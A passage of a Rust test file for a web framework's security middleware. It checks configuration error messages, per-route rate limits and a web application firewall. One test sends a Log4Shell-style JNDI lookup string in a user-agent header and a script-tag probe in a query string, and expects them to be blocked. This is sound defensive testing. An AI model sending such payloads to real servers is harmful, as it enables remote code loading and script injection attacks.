        ("mw.ip_filter({allow: [\"10.0.0.0/33\"]})", "`10.0.0.0/33` is neither an address nor a network"),
        ("mw.ip_filter({allow: [\"exemple.fr\"]})", "`exemple.fr` is neither an address nor a network"),
        ("mw.ip_filter({})", "an empty filter lets everyone in"),
        ("mw.ip_filter({only: [\"10.0.0.1\"]})", "`only` is not an option of the filter"),
        ("mw.host_filter([\"https://exemple.fr\"])", "`https://exemple.fr` is not the name of a host"),
        ("mw.host_filter([])", "give the names the site answers to"),
        ("mw.api_key(\"courte\")", "each of at least 16 characters"),
        ("mw.api_key(\"une-seule-cle-0123456789\" {header: \"x api\"})", "`header` is the name of the header that carries the key"),
        ("mw.api_key(\"une-seule-cle-0123456789\" {cookie: \"k\"})", "the options are `header`"),
        ("mw.maintenance({retry_after: 0})", "`retry_after` is the number of seconds"),
        ("mw.maintenance({allow: [\"partout\"]})", "`partout` is neither an address nor a network"),
        ("mw.maintenance({exempt: [\"health\"]})", "`exempt` lists the paths still served"),
        ("mw.signature(\"\" {provider: :github})", "the secret shared with the sender"),
        ("mw.signature(\"secret\" {provider: :gitlab})", "`provider` is :github, :stripe, :slack or :shopify"),
        ("mw.signature(\"secret\" {})", "give `provider` or `header`"),
        ("mw.signature(\"secret\" {provider: :github header: \"x-sig\"})", "give `provider` or `header`"),
        ("mw.signature(\"secret\" {header: \"x-sig\" encoding: :base32})", "`encoding` is :hex (the default) or :base64"),
        ("mw.csrf({trusted_origins: [\"app.exemple.fr\"]})", "`trusted_origins` lists the other origins allowed to write"),
        ("mw.csrf({trusted_origins: [\"https://app.exemple.fr/chemin\"]})", "`trusted_origins` lists the other origins allowed to write"),
        ("mw.csrf({exempt: [\"webhooks\"]})", "`exempt` lists the paths that are not checked"),
        ("mw.csrf({trust: []})", "the cross-site check has no `trust`"),
        ("mw.shield({csrf: true})", "`csrf` says what the cross-site check lets through"),
        ("mw.shield({csrf: {exempt: \"webhooks\"}})", "`exempt` lists the paths that are not checked"),
        ("mw.shield({error_format: :xml})", "`error_format` is how refusals are answered"),
        ("mw.shield({on_event: \"print\"})", "`on_event` is a function called with each refusal"),
        ("mw.shield({monitor: [:security_headers]})", "`security_headers` cannot only watch"),
        ("mw.shield({monitor: \"waf\"})", "`monitor` is `true`"),
        ("mw.shield({rate_limit: {per_hour: 5}})", "a rate limit has no `per_hour`"),
        ("mw.shield({rate_limit: {burst: 5}})", "a rate limit says how many requests"),
        ("mw.rate_limit({per_second: 5 per_minute: 100})", "give `per_second` or `per_minute`, not both"),
        ("mw.rate_limit({per_second: 0})", "`per_second` is a number of requests"),
        ("mw.rate_limit(\"beaucoup\")", "the limit is a number of requests per minute"),
        ("mw.waf({bodies: true})", "the only option is `headers`"),
        ("mw.idempotency({store: :redis})", "`store` is where the answers are kept"),
    ] {
        let shown = load_error("guards-wrong", &[("app.ry", &app(middleware))]);
        assert!(shown.contains(said), "{middleware}: {said}\n{shown}");
    }
    // One route cannot have an `ETag` of its own: a switch of the whole application.
    let shown = load_error("guards-wrong", &[("app.ry", "fn ok(req) = \"ok\"\napp(\"Faux\") |> on_get(\"/\" ok [mw.etag()])\n")]);
    assert!(shown.contains("`mw.etag()` works for the whole application"), "{shown}");
    let shown =
        load_error("guards-wrong", &[("app.ry", "fn piece(req) = send_file(\"a.txt\" {root: 3})\napp(\"Faux\") |> on_get(\"/\" piece)\n")]);
    assert_eq!(shown, "it loads", "an option is read when the handler runs");
}

#[test]
fn a_rate_with_a_burst_on_one_route() {
    const APP: &str = r#"
fn ok(req) = "ok"
app("Rate")
  |> on_get("/" ok)
  |> on_get("/lent" ok [mw.rate_limit({per_minute: 60 burst: 2})])
  |> on_get("/minute" ok [mw.rate_limit(2)])
  |> on_get("/ouvert" ok [mw.waf({headers: false})])
  |> on_get("/ferme" ok [mw.waf()])
  |> settings({client_ip: :forwarded})
"#;
    with_app("guards-rate", &[("app.ry", APP)], |rt| {
        // Two at once, then one a second; the other routes are not counted.
        assert_eq!(from(rt, "192.0.2.50", "GET", "/lent", &[], "").status, 200);
        assert_eq!(from(rt, "192.0.2.50", "GET", "/lent", &[], "").status, 200);
        let a = from(rt, "192.0.2.50", "GET", "/lent", &[], "");
        assert_eq!((a.status, a.header("retry-after"), a.body.as_str()), (429, Some("1"), "{\"error\":\"too many requests\"}"));
        assert_eq!(from(rt, "192.0.2.51", "GET", "/lent", &[], "").status, 200);
        assert_eq!(from(rt, "192.0.2.50", "GET", "/", &[], "").status, 200);
        std::thread::sleep(std::time::Duration::from_millis(1100));
        assert_eq!(from(rt, "192.0.2.50", "GET", "/lent", &[], "").status, 200);
        assert_eq!(from(rt, "192.0.2.50", "GET", "/lent", &[], "").status, 429);
        // The limit per minute, as it was.
        assert_eq!(from(rt, "192.0.2.50", "GET", "/minute", &[], "").status, 200);
        assert_eq!(from(rt, "192.0.2.50", "GET", "/minute", &[], "").status, 200);
        assert_eq!(from(rt, "192.0.2.50", "GET", "/minute", &[], "").status, 429);
        // The firewall alone reads the headers too, unless it is told not to.
        let attack = [("user-agent", "${jndi:ldap://x/a}")];
        assert_eq!(from(rt, "192.0.2.52", "GET", "/ferme", &attack, "").status, 403);
        assert_eq!(from(rt, "192.0.2.52", "GET", "/ouvert", &attack, "").status, 200);
        assert_eq!(from(rt, "192.0.2.52", "GET", "/ouvert?q=%3Cscript%3E", &[], "").status, 403);
    });
}
